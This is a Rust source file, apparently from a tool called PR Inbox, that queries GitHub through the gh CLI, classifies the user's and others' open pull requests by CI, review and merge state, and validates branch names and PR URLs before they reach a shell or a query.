// GitHub: one GraphQL call through the gh CLI returns your open PRs plus other people's on your plate: waiting
// on your review, assigned to you, or reviewed by you and still open.
// `Pr` is the contract the page, the prompts and this module share.
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::{HashMap, HashSet};
use std::time::Duration;

use crate::util::{first_line, now_ms, sh, utc_iso};

/// Declared from least to most severe, so the worst check decides a PR's CI.
#[derive(Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize, Default, Debug)]
#[serde(rename_all = "lowercase")]
pub enum Ci {
    #[default]
    None,
    Pass,
    Running,
    Fail,
}

// The variant names spell GitHub's MergeableState values, MERGEABLE included.
#[allow(clippy::enum_variant_names)]
#[derive(Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default, Debug)]
#[serde(rename_all = "SCREAMING_SNAKE_CASE")]
pub enum Mergeable {
    Mergeable,
    Conflicting,
    #[default]
    #[serde(other)]
    Unknown,
}

#[derive(Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default, Debug)]
#[serde(rename_all = "SCREAMING_SNAKE_CASE")]
pub enum MergeState {
    Behind,
    Blocked,
    Clean,
    Dirty,
    Draft,
    HasHooks,
    Unstable,
    #[default]
    #[serde(other)]
    Unknown,
}

#[derive(Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Debug)]
#[serde(rename_all = "SCREAMING_SNAKE_CASE")]
pub enum ReviewDecision {
    Approved,
    ChangesRequested,
    ReviewRequired,
}

/// Your latest review on someone else's PR, as GitHub names its state.
#[derive(Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Debug)]
#[serde(rename_all = "SCREAMING_SNAKE_CASE")]
pub enum YourReview {
    Approved,
    ChangesRequested,
    Commented,
    Dismissed,
    Pending,
}

/// The bucket a PR lands in on the page; the ids are the page's LANES ids.
#[derive(Clone, Copy, PartialEq, Eq, Serialize, Debug, Default)]
#[serde(rename_all = "lowercase")]
pub enum Lane {
    #[default]
    Ready,
    Waiting,
    /// Someone else's PR you reviewed, no longer waiting on you; it stays until it is merged or closed.
    Reviewed,
    Fix,
    Changes,
    Behind,
    Conflict,
    Review,
    Checking,
    Draft,
    Stale,
}

#[derive(Clone, Serialize, Debug, PartialEq)]
pub struct Check {
    pub name: String,
    pub url: Option<String>,
    /// True when the check was cancelled rather than failed: the fix is usually a re-run.
    pub cancelled: bool,
}

/// The `thermo-nuclear-review` commit status on a PR's head, as the review skill posted it.
#[derive(Clone, Serialize, Default, Debug, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct ReviewStatus {
    /// GitHub's SUCCESS, FAILURE, ERROR or PENDING.
    pub state: String,
    pub description: String,
    pub posted_at: String,
}

#[derive(Clone, Serialize, Default, Debug)]
#[serde(rename_all = "camelCase")]
pub struct Pr {
    pub repo: String,
    pub name: String,
    pub number: u64,
    pub title: String,
    pub url: String,
    /// GitHub's OPEN, CLOSED or MERGED state, including PRs opened directly from another app.
    pub state: String,
    pub author: String,
    pub is_draft: bool,
    /// Opened from a fork: the head branch lives in another repository than `repo`.
    pub is_cross_repo: bool,
    pub created_at: String,
    pub updated_at: String,
    pub additions: u64,
    pub deletions: u64,
    pub files: u64,
    pub mergeable: Mergeable,
    pub merge_state: MergeState,
    pub review: Option<ReviewDecision>,
    /// People and teams asked to review who have not yet.
    pub reviewers: Vec<String>,
    pub labels: Vec<String>,
    pub open_threads: u64,
    pub head: String,
    pub head_sha: String,
    /// When the head commit was made; empty when GitHub did not say.
    pub committed_at: String,
    pub base: String,
    /// The exact target commit used to compare a review with this PR snapshot.
    pub base_sha: String,
    pub ci: Ci,
    pub failing: Vec<Check>,
    /// Decided when the list is fetched: `classify` for your PRs, Waiting for the rest.
    pub lane: Lane,
    /// The lane the PR would take if it were yours, from `classify`. On your PRs it equals `lane`. On someone
    /// else's, Ready means GitHub merges it as it stands, so you may merge it for them.
    pub merge_lane: Lane,
    /// A run may change code and push on this PR: `write_refusal` has nothing against it.
    pub writable: bool,
    /// You are an admin of the repo, so you can merge past its branch protection.
    pub can_admin: bool,
    /// You can push to the repo, which GitHub requires of anyone merging a PR in it.
    pub can_write: bool,
    /// An admin merge may take this PR: `admin_merge_refusal` has nothing against it.
    pub admin_mergeable: bool,
    /// Your latest review on it, if any. An approval may still leave the PR needing someone else's.
    pub your_review: Option<YourReview>,
    /// A pending request addressed to you or one of your teams, independently of assignment or lane.
    pub review_requested: bool,
    /// The Approve run may take this PR: `approve_refusal` has nothing against it.
    pub approvable: bool,
    /// Who has changes requested on it: each reviewer whose latest review asks for changes.
    pub changes_by: Vec<String>,
    /// When the newest of those reviews was sent; empty when there is none.
    pub changes_at: String,
    /// When your latest review was sent; empty when you have not reviewed it.
    pub your_review_at: String,
    /// The head commit your latest review was made on; empty when you have not reviewed it.
    pub your_review_sha: String,
    /// When someone last asked you by name to review it; empty when nobody has, or on your own PRs.
    pub asked_at: String,
    /// In the PR list, when a team still asked to review it was last asked; empty when none is. The list does not
    /// know your teams, so this may be another team's request. A fresh read of the PR folds your own teams' requests
    /// into `asked_at` and leaves this empty.
    pub team_asked_at: String,
    /// When a person other than the author last reviewed or commented on it; bots do not count. Empty when
    /// nobody has.
    pub feedback_at: String,
    /// The head commit's `thermo-nuclear-review` status, which branch protection merges on; None when it has none.
    pub review_status: Option<ReviewStatus>,
}

impl Pr {
    /// Why a run that changes code and pushes must not work on this PR, checked before anything touches
    /// git and whether or not the repo is cloned here.
    pub fn write_refusal(&self) -> Option<String> {
        if self.is_cross_repo {
            return Some("This PR comes from a fork, so its branch is not on this repo's origin. Open it in Terminal instead.".into());
        }
        for (what, name) in [("branch", &self.head), ("base branch", &self.base)] {
            if !safe_ref(name) {
                return Some(format!("The {what} name '{name}' has characters PR Inbox will not hand to an auto-mode run."));
            }
        }
        None
    }

    /// Why an admin merge must not take this PR. An admin merge skips whatever branch protection lets a repo
    /// admin skip: failing or unfinished checks, a missing approval, changes requested, a branch behind its
    /// base. It takes your PRs and anyone else's alike; the Merge & release dialog names what it skips before
    /// you confirm. It still refuses what GitHub cannot merge at all (conflicts, a draft, mergeability not yet
    /// worked out) and a PR that would merge the normal way.
    pub fn admin_merge_refusal(&self) -> Option<&'static str> {
        if !self.can_admin {
            return Some("You are not an admin of this repo");
        }
        if (if self.is_theirs() { self.merge_lane } else { self.lane }) == Lane::Ready {
            return Some("It can merge the normal way");
        }
        if self.is_draft {
            return Some("It is a draft; mark it ready first");
        }
        if self.mergeable != Mergeable::Mergeable {
            return Some("It has conflicts, or GitHub has not worked out whether it can merge");
        }
        None
    }

    /// Someone else's PR: it sits in a lane of other people's PRs.
    pub fn is_theirs(&self) -> bool {
        matches!(self.lane, Lane::Waiting | Lane::Reviewed)
    }

    /// Why the Approve run, which reviews someone else's PR and approves it from your account, must not take
    /// this PR. Your approval stands while the PR waits for another reviewer's, so it is offered again only
    /// once someone asks for your review again.
    pub fn approve_refusal(&self) -> Option<&'static str> {
        if !matches!(self.lane, Lane::Waiting | Lane::Reviewed) {
            return Some("Only someone else's PR can be approved");
        }
        if self.your_review == Some(YourReview::Approved) && !self.review_requested {
            return Some("You already approved it, and nobody has asked for your review again");
        }
        None
    }
}

#[derive(Serialize, Clone, Default)]
#[serde(rename_all = "camelCase")]
pub struct Snapshot {
    pub fetched_at: u64,
    pub login: String,
    pub mine: Vec<Pr>,
    /// Other people's open PRs, in lane Waiting (your review is requested, or it is assigned to you) or
    /// Reviewed (you reviewed it).
    pub others: Vec<Pr>,
    /// A GraphQL error that left part of the data out; the rest is still shown.
    pub warning: Option<String>,
    /// GitHub is still working out whether one of your PRs can merge, so a refetch soon will differ.
    pub settling: bool,
}

impl Snapshot {
    pub fn find(&self, url: &str) -> Option<&Pr> {
        self.mine.iter().chain(&self.others).find(|p| p.url == url)
    }
}

const FIELDS: &str = r#"
  number title url state isDraft isCrossRepository createdAt updatedAt additions deletions changedFiles
  mergeable mergeStateStatus reviewDecision headRefName headRefOid baseRefName baseRefOid
  author { login }
  repository { nameWithOwner name isArchived viewerPermission }
  reviewRequests(first: 100) { nodes { requestedReviewer { ... on User { login } ... on Team { name slug organization { login } } } } }
  reviewThreads(first: 100) { nodes { isResolved } }
  labels(first: 20) { nodes { name } }
  viewerLatestReview { state submittedAt commit { oid } }
  timelineItems(itemTypes: [REVIEW_REQUESTED_EVENT], last: 100) { nodes { ... on ReviewRequestedEvent { createdAt requestedReviewer { ... on User { login } ... on Team { slug organization { login } } } } } }
  latestOpinionatedReviews(first: 20) { nodes { state submittedAt author { login } } }
  reviews(last: 20) { nodes { submittedAt author { __typename login } } }
  comments(last: 20) { nodes { createdAt author { __typename login } } }
  commits(last: 1) { nodes { commit { committedDate statusCheckRollup { state contexts(first: 100) { nodes {
    __typename
    ... on CheckRun { name conclusion status detailsUrl startedAt completedAt }
    ... on StatusContext { context state description targetUrl createdAt }
  } } } } } }"#;

/// The inbox as four GraphQL queries GitHub answers side by side: your open PRs, then one search per list of other
/// people's PRs. One query holding all four took about 5 s, since GitHub resolves its fields one after another.
fn queries() -> [(&'static str, String, Option<&'static str>); 4] {
    let search = |alias: &str| format!(r#"query($q: String!) {{ {alias}: search(query: $q, type: ISSUE, first: 50) {{ nodes {{ ... on PullRequest {{ {FIELDS} }} }} }} }}"#);
    [
        ("viewer", format!(r#"query {{ viewer {{ login pullRequests(states: OPEN, first: 100, orderBy: {{field: UPDATED_AT, direction: DESC}}) {{ nodes {{ {FIELDS} }} }} }} }}"#), None),
        ("reviews", search("reviews"), Some("is:open is:pr archived:false review-requested:@me")),
        ("assigned", search("assigned"), Some("is:open is:pr archived:false assignee:@me -author:@me")),
        ("reviewed", search("reviewed"), Some("is:open is:pr archived:false reviewed-by:@me -author:@me")),
    ]
}

pub(crate) const FAILED: [&str; 6] = ["FAILURE", "TIMED_OUT", "STARTUP_FAILURE", "ACTION_REQUIRED", "ERROR", "CANCELLED"];

fn text(v: &Value, ptr: &str) -> String {
    v.pointer(ptr).and_then(Value::as_str).unwrap_or("").to_string()
}

fn count(v: &Value, key: &str) -> u64 {
    v[key].as_u64().unwrap_or(0)
}

/// One check as GitHub last reported it: a CheckRun or a commit StatusContext.
struct Latest<'a> {
    name: &'a str,
    ci: Ci,
    cancelled: bool,
    url: Option<&'a str>,
    at: &'a str,
}

/// A check conclusion, a StatusContext state or a rollup state.
fn ci_of(state: &str) -> Ci {
    match state {
        s if FAILED.contains(&s) => Ci::Fail,
        "PENDING" | "EXPECTED" => Ci::Running,
        _ => Ci::Pass,
    }
}

/// A check re-run on the same commit shows up once per run. Keep the newest per name, so a check that
/// failed and then passed after a re-run counts as passed.
fn latest_checks(contexts: &[Value]) -> Vec<Latest<'_>> {
    let mut by_name: HashMap<&str, Latest> = HashMap::new();
    for c in contexts {
        // A review status pending with "Needs a human:" waits on a reviewer, not on CI. Counting it as running
        // kept Auto thermo from ever starting the review that clears it.
        if crate::review_flow::is_handoff(c["context"].as_str().unwrap_or(""), c["state"].as_str().unwrap_or(""), c["description"].as_str()) {
            continue;
        }
        let check = if c["__typename"] == "CheckRun" {
            let conclusion = c["conclusion"].as_str().unwrap_or("");
            let (ci, cancelled) = match c["status"].as_str() {
                Some("COMPLETED") => (ci_of(conclusion), conclusion == "CANCELLED"),
                None | Some("PENDING" | "QUEUED" | "IN_PROGRESS") => (Ci::Running, false),
                // WAITING and REQUESTED have always counted as passing; changing that is a separate decision.
                Some(_) => (Ci::Pass, false),
            };
            Latest {
                name: c["name"].as_str().unwrap_or("check"),
                ci,
                cancelled,
                url: c["detailsUrl"].as_str(),
                at: c["completedAt"].as_str().or(c["startedAt"].as_str()).unwrap_or(""),
            }
        } else {
            let state = c["state"].as_str().unwrap_or("");
            Latest { name: c["context"].as_str().unwrap_or("status"), ci: ci_of(state), cancelled: false, url: c["targetUrl"].as_str(), at: c["createdAt"].as_str().unwrap_or("") }
        };
        // RFC 3339 timestamps from one API sort as strings; a still-running check has none and wins.
        let newer = by_name.get(check.name).is_none_or(|old| check.at.is_empty() || (!old.at.is_empty() && check.at > old.at));
        if newer {
            by_name.insert(check.name, check);
        }
    }
    let mut checks: Vec<Latest> = by_name.into_values().collect();
    checks.sort_by(|a, b| a.name.cmp(b.name));
    checks
}

/// Each check in `contexts` (CheckRun and StatusContext nodes) by name, read the way a PR's checks are, and
/// whether its newest run was cancelled.
pub(crate) fn check_states(contexts: &[Value]) -> Vec<(String, Ci, bool)> {
    latest_checks(contexts).into_iter().map(|c| (c.name.to_string(), c.ci, c.cancelled)).collect()
}

/// The newest `thermo-nuclear-review` status among the head commit's contexts.
fn review_status(contexts: &[Value]) -> Option<ReviewStatus> {
    contexts
        .iter()
        .filter(|c| c["__typename"] == "StatusContext" && c["context"] == crate::review_flow::HANDOFF_CONTEXT)
        .max_by(|a, b| a["createdAt"].as_str().unwrap_or("").cmp(b["createdAt"].as_str().unwrap_or("")))
        .map(|c| ReviewStatus { state: text(c, "/state"), description: text(c, "/description"), posted_at: text(c, "/createdAt") })
}

/// Adapts one GraphQL PullRequest node to the `Pr` contract.
fn to_pr(n: &Value) -> Pr {
    let rollup = n.pointer("/commits/nodes/0/commit/statusCheckRollup").unwrap_or(&Value::Null);
    let contexts = rollup.pointer("/contexts/nodes").and_then(Value::as_array).cloned().unwrap_or_default();
    let checks = latest_checks(&contexts);
    let failing: Vec<Check> = checks
        .iter()
        .filter(|c| c.ci == Ci::Fail)
        .map(|c| Check { name: c.name.to_string(), url: c.url.filter(|u| u.starts_with("https://")).map(String::from), cancelled: c.cancelled })
        .collect();
    let ci = checks.iter().map(|c| c.ci).max().or_else(|| rollup["state"].as_str().map(ci_of)).unwrap_or_default();
    let nodes = |ptr: &str| n.pointer(ptr).and_then(Value::as_array).cloned().unwrap_or_default();
    let mut pr = Pr {
        repo: text(n, "/repository/nameWithOwner"),
        name: text(n, "/repository/name"),
        number: count(n, "number"),
        title: text(n, "/title"),
        url: text(n, "/url"),
        state: text(n, "/state"),
        author: n.pointer("/author/login").and_then(Value::as_str).unwrap_or("ghost").to_string(),
        is_draft: n["isDraft"] == true,
        is_cross_repo: n["isCrossRepository"] == true,
        created_at: text(n, "/createdAt"),
        updated_at: text(n, "/updatedAt"),
        additions: count(n, "additions"),
        deletions: count(n, "deletions"),
        files: count(n, "changedFiles"),
        // A value this binary does not know reads as UNKNOWN, or as no review decision.
        mergeable: serde_json::from_value(n["mergeable"].clone()).unwrap_or_default(),
        merge_state: serde_json::from_value(n["mergeStateStatus"].clone()).unwrap_or_default(),
        review: serde_json::from_value(n["reviewDecision"].clone()).unwrap_or_default(),
        reviewers: nodes("/reviewRequests/nodes")
            .iter()
            .filter_map(|r| r.pointer("/requestedReviewer/login").or(r.pointer("/requestedReviewer/name")).and_then(Value::as_str).map(String::from))
            .collect(),
        labels: nodes("/labels/nodes").iter().filter_map(|l| l["name"].as_str().map(String::from)).collect(),
        open_threads: nodes("/reviewThreads/nodes").iter().filter(|t| t["isResolved"] == false).count() as u64,
        head: text(n, "/headRefName"),
        head_sha: text(n, "/headRefOid"),
        committed_at: text(n, "/commits/nodes/0/commit/committedDate"),
        base: text(n, "/baseRefName"),
        base_sha: text(n, "/baseRefOid"),
        ci,
        failing,
        lane: Lane::default(),
        // Decided with the lane; until then the PR reads as not ready.
        merge_lane: Lane::Checking,
        writable: false,
        can_admin: text(n, "/repository/viewerPermission") == "ADMIN",
        can_write: matches!(text(n, "/repository/viewerPermission").as_str(), "WRITE" | "MAINTAIN" | "ADMIN"),
        admin_mergeable: false,
        // No review, or a state this binary does not know, reads as None.
        your_review: serde_json::from_value(n["viewerLatestReview"]["state"].clone()).ok(),
        review_requested: false,
        approvable: false,
        changes_by: Vec::new(),
        changes_at: String::new(),
        your_review_at: text(n, "/viewerLatestReview/submittedAt"),
        your_review_sha: text(n, "/viewerLatestReview/commit/oid"),
        asked_at: String::new(),
        team_asked_at: String::new(),
        feedback_at: feedback_at(n),
        review_status: review_status(&contexts),
    };
    for r in nodes("/latestOpinionatedReviews/nodes").iter().filter(|r| r["state"] == "CHANGES_REQUESTED") {
        pr.changes_by.push(r.pointer("/author/login").and_then(Value::as_str).unwrap_or("ghost").to_string());
        pr.changes_at = pr.changes_at.clone().max(text(r, "/submittedAt"));
    }
    pr.writable = pr.write_refusal().is_none();
    pr
}

/// When a person other than the author of the PR in node `n` last sent a review or a comment on it.
fn feedback_at(n: &Value) -> String {
    let author = text(n, "/author/login");
    let by_person = |e: &&Value| e.pointer("/author/__typename").and_then(Value::as_str) == Some("User")
        && e.pointer("/author/login").and_then(Value::as_str).is_some_and(|l| l != author);
    let at = |list: &str, field: &str| n.pointer(list).and_then(Value::as_array).into_iter().flatten().filter(by_person)
        .map(|e| text(e, field)).max().unwrap_or_default();
    at("/reviews/nodes", "/submittedAt").max(at("/comments/nodes", "/createdAt"))
}

/// When `login` was last asked by name to review the PR in node `n`; empty when never.
fn asked_at(n: &Value, login: &str) -> String {
    let nodes = n.pointer("/timelineItems/nodes").and_then(Value::as_array).cloned().unwrap_or_default();
    nodes.iter().filter(|e| e.pointer("/requestedReviewer/login").and_then(Value::as_str) == Some(login)).map(|e| text(e, "/createdAt")).max().unwrap_or_default()
}

/// When a team still asked to review the PR in node `n` was last asked; empty when no team is.
fn team_asked_at(n: &Value) -> String {
    let pending: Vec<Value> = n.pointer("/reviewRequests/nodes").and_then(Value::as_array).into_iter().flatten().map(|r| r["requestedReviewer"].clone()).collect();
    n.pointer("/timelineItems/nodes").and_then(Value::as_array).into_iter().flatten()
        .filter(|event| requested_team(&event["requestedReviewer"], &pending))
        .map(|event| text(event, "/createdAt")).max().unwrap_or_default()
}

fn user_requested(n: &Value, login: &str) -> bool {
    !login.is_empty() && n.pointer("/reviewRequests/nodes").and_then(Value::as_array).into_iter().flatten()
        .any(|request| request.pointer("/requestedReviewer/login").and_then(Value::as_str) == Some(login))
}

fn requested_team(reviewer: &Value, teams: &[Value]) -> bool {
    reviewer["slug"].is_string() && reviewer["organization"]["login"].is_string()
        && teams.iter().any(|team| team["slug"] == reviewer["slug"] && team["organization"]["login"] == reviewer["organization"]["login"])
}

/// Which bucket one of your PRs belongs in: the first rule that matches wins. A PR last updated at or
/// before `stale_cutoff` can go stale; a head commit made after `fresh_cutoff` may not have reported checks yet.
fn classify(pr: &Pr, stale_cutoff: &str, fresh_cutoff: &str) -> Lane {
    let stale = !pr.updated_at.is_empty() && pr.updated_at.as_str() <= stale_cutoff;
    if stale && (pr.mergeable == Mergeable::Conflicting || pr.is_draft) {
        return Lane::Stale;
    }
    // UNSTABLE means only checks GitHub does not require are failing: the PR can still merge.
    if pr.ci == Ci::Fail && pr.merge_state != MergeState::Unstable {
        return Lane::Fix;
    }
    if pr.mergeable == Mergeable::Conflicting {
        return Lane::Conflict;
    }
    if pr.ci == Ci::Running || pr.mergeable == Mergeable::Unknown {
        return Lane::Checking;
    }
    if pr.is_draft {
        return Lane::Draft;
    }
    if pr.review == Some(ReviewDecision::ChangesRequested) {
        return Lane::Changes;
    }
    if pr.merge_state == MergeState::Behind {
        return Lane::Behind;
    }
    if pr.review == Some(ReviewDecision::ReviewRequired) || pr.merge_state == MergeState::Blocked {
        return Lane::Review;
    }
    // A fresh push has no checks until CI picks it up, so it waits before it is offered to Merge all. An
    // older commit with none stays Ready: some repos and paths never run CI, and the row says "No checks".
    if pr.ci == Ci::None && pr.committed_at.as_str() > fresh_cutoff {
        return Lane::Checking;
    }
    Lane::Ready
}

/// Builds the snapshot from a GraphQL response. A response with errors still carries the data it could
/// resolve (failed nodes come back null), so it is shown with a warning rather than dropped.
pub fn parse_snapshot(doc: &Value) -> Result<Snapshot, String> {
    let warning = doc["errors"].as_array().and_then(|e| e.first()).and_then(|e| e["message"].as_str()).map(String::from);
    if doc["data"].is_null() {
        return Err(warning.unwrap_or_else(|| "GitHub returned no data".into()));
    }
    let now = now_ms();
    let stale_cutoff = utc_iso(now.saturating_sub(7 * 86_400_000));
    let fresh_cutoff = utc_iso(now.saturating_sub(15 * 60_000));
    let live = |n: &&Value| n["url"].is_string() && n.pointer("/repository/isArchived") != Some(&Value::Bool(true));
    let nodes = |ptr: &str| doc.pointer(ptr).and_then(Value::as_array).cloned().unwrap_or_default();
    let mut mine: Vec<Pr> = nodes("/data/viewer/pullRequests/nodes").iter().filter(live).map(to_pr).collect();
    for pr in &mut mine {
        pr.lane = classify(pr, &stale_cutoff, &fresh_cutoff);
        pr.merge_lane = pr.lane;
        pr.admin_mergeable = pr.admin_merge_refusal().is_none();
    }
    // Each PR is listed once, in the first list that has it: a reviewed PR whose review is requested again waits.
    let login = text(doc, "/data/viewer/login");
    let mut seen: HashSet<String> = mine.iter().map(|p| p.url.clone()).collect();
    let others: Vec<Pr> = [("/data/reviews/nodes", Lane::Waiting, true), ("/data/assigned/nodes", Lane::Waiting, false), ("/data/reviewed/nodes", Lane::Reviewed, false)]
        .iter()
        .flat_map(|&(ptr, lane, requested)| nodes(ptr).into_iter().map(move |n| (n, lane, requested)))
        .filter(|(n, _, _)| live(&n) && n["url"].as_str().is_some_and(|u| seen.insert(u.to_string())))
        .map(|(n, lane, requested)| {
            // GitHub's review-requested search includes team requests. Assignment alone is not a request.
            let mut pr = Pr { lane, review_requested: requested || user_requested(&n, &login), asked_at: asked_at(&n, &login), team_asked_at: team_asked_at(&n), ..to_pr(&n) };
            pr.merge_lane = classify(&pr, &stale_cutoff, &fresh_cutoff);
            pr.approvable = pr.approve_refusal().is_none();
            pr.admin_mergeable = pr.admin_merge_refusal().is_none();
            pr
        })
        .collect();
    let settling = mine.iter().any(|p| p.mergeable == Mergeable::Unknown);
    Ok(Snapshot { fetched_at: now, login, mine, others, warning, settling })
}

pub async fn fetch_prs() -> Result<Snapshot, String> {
    let answers = futures_join(queries().into_iter().map(|(alias, query, search)| async move {
        let q = format!("query={query}");
        let filter = search.map(|s| format!("q={s}"));
        let mut args = vec!["api", "graphql", "-f", q.as_str()];
        if let Some(f) = &filter { args.extend(["-f", f.as_str()]); }
        (alias, sh("gh", &args, Duration::from_secs(60)).await)
    }))
    .await;
    // gh exits 1 when the response carries any GraphQL error, even next to complete data. Your own PRs must
    // load; a search that fails only leaves a warning, like a GraphQL error inside one query did before.
    let mut data = serde_json::Map::new();
    let mut errors = Vec::new();
    for (alias, out) in answers {
        match serde_json::from_str::<Value>(&out.stdout) {
            Ok(doc) if doc["data"].get(alias).is_some() => {
                data.insert(alias.into(), doc["data"][alias].clone());
                errors.extend(doc["errors"].as_array().cloned().unwrap_or_default());
            }
            _ => {
                let msg = first_line(&out.stderr);
                let msg = if msg.is_empty() { format!("gh exited with {}", out.code) } else { msg };
                if alias == "viewer" { return Err(msg); }
                errors.push(serde_json::json!({ "message": msg }));
            }
        }
    }
    let mut doc = serde_json::json!({ "data": data });
    if !errors.is_empty() { doc["errors"] = Value::Array(errors); }
    parse_snapshot(&doc)
}

/// Runs the futures side by side and returns their results in order.
async fn futures_join<F: std::future::Future + Send + 'static>(futures: impl IntoIterator<Item = F>) -> Vec<F::Output>
where F::Output: Send + 'static {
    let handles: Vec<_> = futures.into_iter().map(tokio::spawn).collect();
    let mut out = Vec::with_capacity(handles.len());
    for h in handles { out.push(h.await.expect("inbox query task panicked")); }
    out
}

#[derive(Serialize)]
pub struct LinkedPr {
    pub login: String,
    pub pr: Pr,
}

/// A directly opened PR need not be authored by, assigned to or awaiting review from the viewer.
fn parse_linked_pr(doc: &Value) -> Result<LinkedPr, String> {
    if let Some(error) = doc["errors"].as_array().and_then(|errors| errors.first()) {
        return Err(error["message"].as_str().unwrap_or("GitHub could not load this pull request").into());
    }
    let login = text(doc, "/data/viewer/login");
    let node = &doc["data"]["repository"]["pullRequest"];
    if login.is_empty() || !node["url"].as_str().is_some_and(is_pr_url) || !matches!(node["state"].as_str(), Some("OPEN" | "CLOSED" | "MERGED")) {
        return Err("Pull request not found, or your GitHub account cannot access it".into());
    }
    let mut pr = to_pr(node);
    let now = now_ms();
    pr.merge_lane = classify(&pr, &utc_iso(now.saturating_sub(7 * 86_400_000)), &utc_iso(now.saturating_sub(15 * 60_000)));
    if pr.author == login {
        pr.lane = pr.merge_lane;
        pr.admin_mergeable = pr.admin_merge_refusal().is_none();
    } else {
        pr.review_requested = user_requested(node, &login);
        // The linked fetch adds the viewer's team memberships only when a pending team request exists.
        let teams = doc["viewerTeams"].as_array().map(Vec::as_slice).unwrap_or(&[]);
        let team_asked_at = node.pointer("/timelineItems/nodes").and_then(Value::as_array).into_iter().flatten()
            .filter(|event| requested_team(&event["requestedReviewer"], teams))
            .map(|event| text(event, "/createdAt")).max().unwrap_or_default();
        let team_pending = node.pointer("/reviewRequests/nodes").and_then(Value::as_array).into_iter().flatten()
            .any(|request| requested_team(&request["requestedReviewer"], teams));
        // A team can still be waiting for other members after you approved. Only a later request resets it.
        pr.review_requested |= team_pending && (pr.your_review != Some(YourReview::Approved)
            || (!pr.your_review_at.is_empty() && team_asked_at > pr.your_review_at));
        pr.lane = if pr.your_review.is_some() && !pr.review_requested { Lane::Reviewed } else { Lane::Waiting };
        pr.asked_at = asked_at(node, &login);
        if team_pending { pr.asked_at = pr.asked_at.max(team_asked_at); }
        pr.approvable = pr.approve_refusal().is_none();
        pr.admin_mergeable = pr.admin_merge_refusal().is_none();
    }
    if pr.state != "OPEN" || node["repository"]["isArchived"] == true {
        pr.writable = false;
        pr.admin_mergeable = false;
        pr.approvable = false;
    }
    Ok(LinkedPr { login, pr })
}

pub async fn fetch_linked_pr(url: &str) -> Result<LinkedPr, String> {
    // Keep this check here too: other server callers must not interpolate an unchecked URL into GraphQL.
    if !is_pr_url(url) {
        return Err("Not a pull request URL".into());
    }
    let parts: Vec<_> = url.trim_start_matches("https://github.com/").split('/').collect();
    let query = format!("query=query($owner: String!, $repo: String!, $number: Int!) {{ viewer {{ login }} repository(owner: $owner, name: $repo) {{ pullRequest(number: $number) {{ {FIELDS} }} }} }}");
    let owner = format!("owner={}", parts[0]);
    let repo = format!("repo={}", parts[1]);
    let number = format!("number={}", parts[3]);
    let out = sh("gh", &["api", "graphql", "-f", &query, "-f", &owner, "-f", &repo, "-F", &number], Duration::from_secs(60)).await;
    if out.code != 0 {
        return Err(first_line(&out.stderr));
    }
    let doc = serde_json::from_str(&out.stdout).map_err(|e| format!("GitHub returned unreadable PR data: {e}"))?;
    let mut doc: Value = doc;
    let has_team_request = doc.pointer("/data/repository/pullRequest/reviewRequests/nodes").and_then(Value::as_array).into_iter().flatten()
        .any(|request| request["requestedReviewer"]["slug"].is_string());
    if has_team_request {
        let out = sh("gh", &["api", "user/teams?per_page=100", "--paginate", "--slurp"], Duration::from_secs(60)).await;
        if out.code != 0 { return Err(format!("Could not check requested team membership: {}", first_line(&out.stderr))); }
        let pages: Vec<Vec<Value>> = serde_json::from_str(&out.stdout).map_err(|e| format!("GitHub returned unreadable team memberships: {e}"))?;
        doc["viewerTeams"] = Value::Array(pages.into_iter().flatten().collect());
    }
    parse_linked_pr(&doc)
}

/// The last PR list, shared by the page, the run starter and the morning summary, so a run is always
/// described by what GitHub says now rather than by what a page fetched minutes ago.
#[derive(Default)]
pub struct Cache {
    last: std::sync::Mutex<Option<Snapshot>>,
    /// One fetch at a time: a caller that waited on another's fetch takes its answer instead of fetching again.
    flight: tokio::sync::Mutex<()>,
}

impl Cache {
    pub async fn refresh(&self) -> Result<Snapshot, String> {
        let asked = now_ms();
        let _turn = self.flight.lock().await;
        if let Some(snap) = self.last.lock().unwrap().clone().filter(|s| s.fetched_at >= asked) {
            return Ok(snap);
        }
        let snap = fetch_prs().await?;
        *self.last.lock().unwrap() = Some(snap.clone());
        Ok(snap)
    }

    /// The cached list while it is under a minute old, otherwise a fresh one.
    pub async fn recent(&self) -> Result<Snapshot, String> {
        self.within(60_000).await
    }

    /// The cached list while it is under `max_age_ms` old, otherwise a fresh one.
    pub async fn within(&self, max_age_ms: u64) -> Result<Snapshot, String> {
        let cached = self.last.lock().unwrap().clone().filter(|s| now_ms().saturating_sub(s.fetched_at) < max_age_ms);
        match cached {
            Some(snap) => Ok(snap),
            None => self.refresh().await,
        }
    }

    /// An open PR as GitHub has it now: from the recent inbox, or fetched directly when it is outside it.
    /// Directly opening a PR does not add it to the inbox or any of its bulk actions.
    pub async fn open_pr(&self, url: &str) -> Result<Option<Pr>, String> {
        let snap = self.recent().await?;
        if let Some(pr) = snap.find(url) {
            return Ok(Some(pr.clone()));
        }
        let linked = fetch_linked_pr(url).await?;
        Ok((linked.pr.state == "OPEN").then_some(linked.pr))
    }
}

pub fn is_pr_url(url: &str) -> bool {
    let Some(rest) = url.strip_prefix("https://github.com/") else { return false };
    let word = |p: &str| !p.is_empty() && p.chars().all(|c| c.is_ascii_alphanumeric() || "._-".contains(c));
    matches!(rest.split('/').collect::<Vec<_>>()[..], [owner, repo, "pull", n] if word(owner) && word(repo) && !n.is_empty() && n.chars().all(|c| c.is_ascii_digit()))
}

/// Branch names a background run may type into a shell. Git and GitHub accept `$`, backticks, `;` and a
/// leading `-` in ref names; a run in auto mode pastes the name into Bash, so anything else is refused.
pub fn safe_ref(name: &str) -> bool {
    !name.is_empty()
        && !name.starts_with('-')
        && !name.contains("..")
        && name.chars().all(|c| c.is_ascii_alphanumeric() || "._/-".contains(c))
}

/// A full 40-character commit id, the only form a merge pin or a review record accepts.
pub fn is_full_sha(s: &str) -> bool {
    s.len() == 40 && s.bytes().all(|b| b.is_ascii_hexdigit())
}

/// The gh actions the page can run on a PR.
#[derive(Clone, Copy, PartialEq, Eq, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum PrAction {
    Merge,
    /// A merge with your admin rights, past the required approval and the up-to-date rule.
    #[serde(rename = "admin-merge")]
    AdminMerge,
    Update,
    Ready,
    Close,
}

impl PrAction {
